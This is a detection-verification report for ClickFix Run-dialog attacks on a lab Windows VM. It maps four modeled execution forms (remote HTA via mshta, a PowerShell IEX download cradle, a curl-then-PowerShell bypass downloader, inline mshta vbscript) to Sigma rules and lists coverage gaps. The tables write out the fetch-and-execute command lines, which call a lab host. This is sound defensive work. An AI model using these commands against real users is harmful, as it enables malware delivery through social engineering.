# Verification scenarios: clickfix-runmru-execution

## Scope

Using `NETWORK.md` as the authoritative topology, the verified victim was
**win10inv** (VM 120, Windows 10 build 19045) at
`192.168.1.70` on the target network `192.168.1.0/24`. The benign payload host
and callback sink was **kali** at `192.168.4.50:8080` on `192.168.4.0/24`.
Those were the two verification destinations. The `10.9.0.0/24` management
network was control-plane context only and was never an attack destination.

No traffic attributable to the declared attack tools (`mshta.exe`,
`powershell.exe`, `cmd.exe`, and `curl.exe`) left the lab: their recorded
connections went only to `192.168.4.50:8080`. The only off-lab traffic reported
by the post-run `check-lab-scope.py` manifest was OS telemetry,
`svchost.exe -> a public DNS resolver` DNS. Attribution is by Sysmon EID 3 because the .21
lab has no NSM. The supplied normalized JSON contains the seven attack-tool
EID 3 events but not that separate manifest event, so the latter attribution
cannot be independently re-derived from `clickfix-telemetry.json`.

The absence of Zeek/Suricata is a documented **LAB-CAPABILITY**, not negative
network evidence; see [lab-capabilities.md](../../../../playbooks/lab-capabilities.md).
This verification's network dimension is endpoint-only Sysmon EID 3 and EID
22 plus the kali application callback log.

This iteration verifies four execution forms after a ClickFix lure has induced
a Run-dialog paste. It does not detect the lure page, social-engineering text,
clipboard operation, or human interaction itself.

## Run method and provenance

The run window was `2026-12-10T14:20:49Z` through
`2026-12-10T14:21:21Z`. A PowerShell trigger launched through the Proxmox guest
agent ran `C:\lab\victim-run-iter2.ps1` as `NT AUTHORITY\SYSTEM`. For each form,
it wrote the modeled command to `HKU\.DEFAULT\...\Explorer\RunMRU`, updated
`MRUList`, and started the corresponding executable.

This matters for lineage: the top process in every form has the guest-agent
PowerShell trigger as its parent. In particular, Form A's top `mshta.exe`
record 43066 has `ParentImage` PowerShell and `ParentCommandLine` ending in
`-File C:\lab\victim-run-iter2.ps1`; it is not parented by `explorer.exe`.
The RunMRU EID 13 records independently establish the Run-dialog provenance
artifact used by the detection, but this programmatic lab model does not prove
that a human pasted the commands or pressed Enter.

## Four forms verified in iteration 2

| Form | RunMRU evidence | Process, file, and network evidence | ATT&CK mapping |
| --- | --- | --- | --- |
| **A — remote HTA** | Record 43054: `mshta http://192.168.4.50:8080/verify.hta\1` | Records 43066, 43165, and 43176 show `mshta -> cmd` with `set x=pow`, `set y=ershell`, `call %x%%y%`, and `EncodedCommand`, then PowerShell `-EncodedCommand`. EID 3 records 43998/43999/44002 reached kali. EID 11 records 43160/43358/43444 show the cached HTA and markers. The top mshta parent is the trigger, not Explorer. | T1204.002; T1218.005; T1059.001 |
| **B — PowerShell download cradle** | Record 44035: `powershell -NoProfile -WindowStyle Hidden -Command "IEX (New-Object Net.WebClient).DownloadString('http://192.168.4.50:8080/cradle')"\1` | Record 44037 is the single PowerShell process with that command line. EID 3 records 44328/44329 reached kali for the cradle and `/doneB`; EID 4104 records 849/851 expose the cradle and benign returned stage; EID 11 record 44300 is marker B. | T1204.002; T1059.001 |
| **C — cmd downloader** | Record 44334: `cmd /c curl.exe -s http://192.168.4.50:8080/cmddl -o %TEMP%\c.ps1 & powershell.exe -ExecutionPolicy Bypass -File %TEMP%\c.ps1\1` (Sysmon escapes the percent characters in `Details`) | Records 44336, 44340, and 44344 show `cmd -> curl` and `cmd -> powershell -File C:\Windows\TEMP\c.ps1`. Curl EID 3 record 44669 reached kali; PowerShell EID 3 record 44670 called `/doneC`. EID 11 records 44341/44521 show `c.ps1` and marker C; EID 4104 record 864 shows the benign script. | T1204.002; T1059.001; T1105 |
| **D — inline mshta vbscript** | Record 44671: `mshta vbscript:Execute("CreateObject(""Scripting.FileSystemObject"").CreateTextFile(...).WriteLine(...) : window.close")\1` | Record 44673 is a single `mshta.exe`; EID 11 record 44684 attributes marker D directly to the same process GUID. No process-creation event has that mshta GUID as `ParentProcessGuid`, and no EID 3 event has it as `ProcessGuid`: no child interpreter and no network were observed. | T1204.002; T1218.005 |

The benign payload set is declared as
`evidence/payloads/verify.hta`, `evidence/payloads/server.py`, and
`evidence/payloads/stage1-decoded.ps1`; `evidence/SHA256SUMS.txt` records their
SHA-256 values. Those three payload files are not present in this supplied
working copy, so their hashes could not be recomputed here. The payload
behavior itself is exposed by process, PowerShell, file, network, and callback
telemetry.

## Rule coverage and precision

- `registry_set_clickfix_runmru_download.yml` is the primary cross-form rule.
  Its RunMRU path plus command-token logic matches records 43054, 44035, 44334,
  and 44671: Forms A, B, C, and D.
- `proc_creation_mshta_spawns_shell.yml` matches Form A at record 43165 because
  mshta spawned cmd. Form D does **not** match: its behavior remained inside
  mshta and produced no child process. The primary RunMRU rule is the backstop.
- `proc_creation_runmru_split_var_encoded_powershell.yml` matches Form A's
  record 43165 and its `set` + `call %...%` + `EncodedCommand` conjunction.
- `proc_creation_cmd_child_http_download_to_file.yml` matches Form C's curl
  record 44340. It clears the thin supporting-coverage bar for T1105 by using
  the command-shell parent, remote URL, and file-output behavior without
  requiring a particular downloader filename. It remains a medium-FP hunt.

Form B's IEX/WebClient download cradle and tool-specific curl/certutil
downloaders have SigmaHQ coverage and are listed in `verification.json` for
adopt-and-measure. The local Form C rule is not a filename-specific duplicate;
its added value is alternate or renamed client coverage.

## LAB-CAPABILITY gaps and future scenarios

The following are recorded as future work and were **not** verified in this
run:

- **FileFix / Explorer address-bar paste.** This flow produces no RunMRU
  artifact, so the primary RunMRU rule is structurally blind to it. It needs a
  different provenance signal and a genuine interactive test.
- **Genuine interactive Run-dialog paste.** Capture an `explorer.exe`-parented
  launch and `HKU\<SID>\...\RunMRU`. This lab used the guest-agent trigger, so
  the outer parent is PowerShell and the hive is `HKU\.DEFAULT`; the EID 13
  artifact establishes modeled Run-dialog provenance independently of the
  noninteractive parent but does not prove a human action.
- **WebDAV/UNC map variant.** No WebDAV service or UNC share was stood up in
  this run, so no mapped-drive, UNC, WebClient-service, or related network
  behavior is claimed.
- **NSM enrichment.** Zeek/Suricata and packet capture were unavailable. HTTP
  headers and the callback log's User-Agent values are not inputs to the Sigma
  rules and cannot substitute for NSM validation.

Finally, this is a positive execution set, not a clean-corpus evaluation. All
four rules remain experimental and all precision assessments remain
provisional until the independent audit gate measures false positives and
recall.
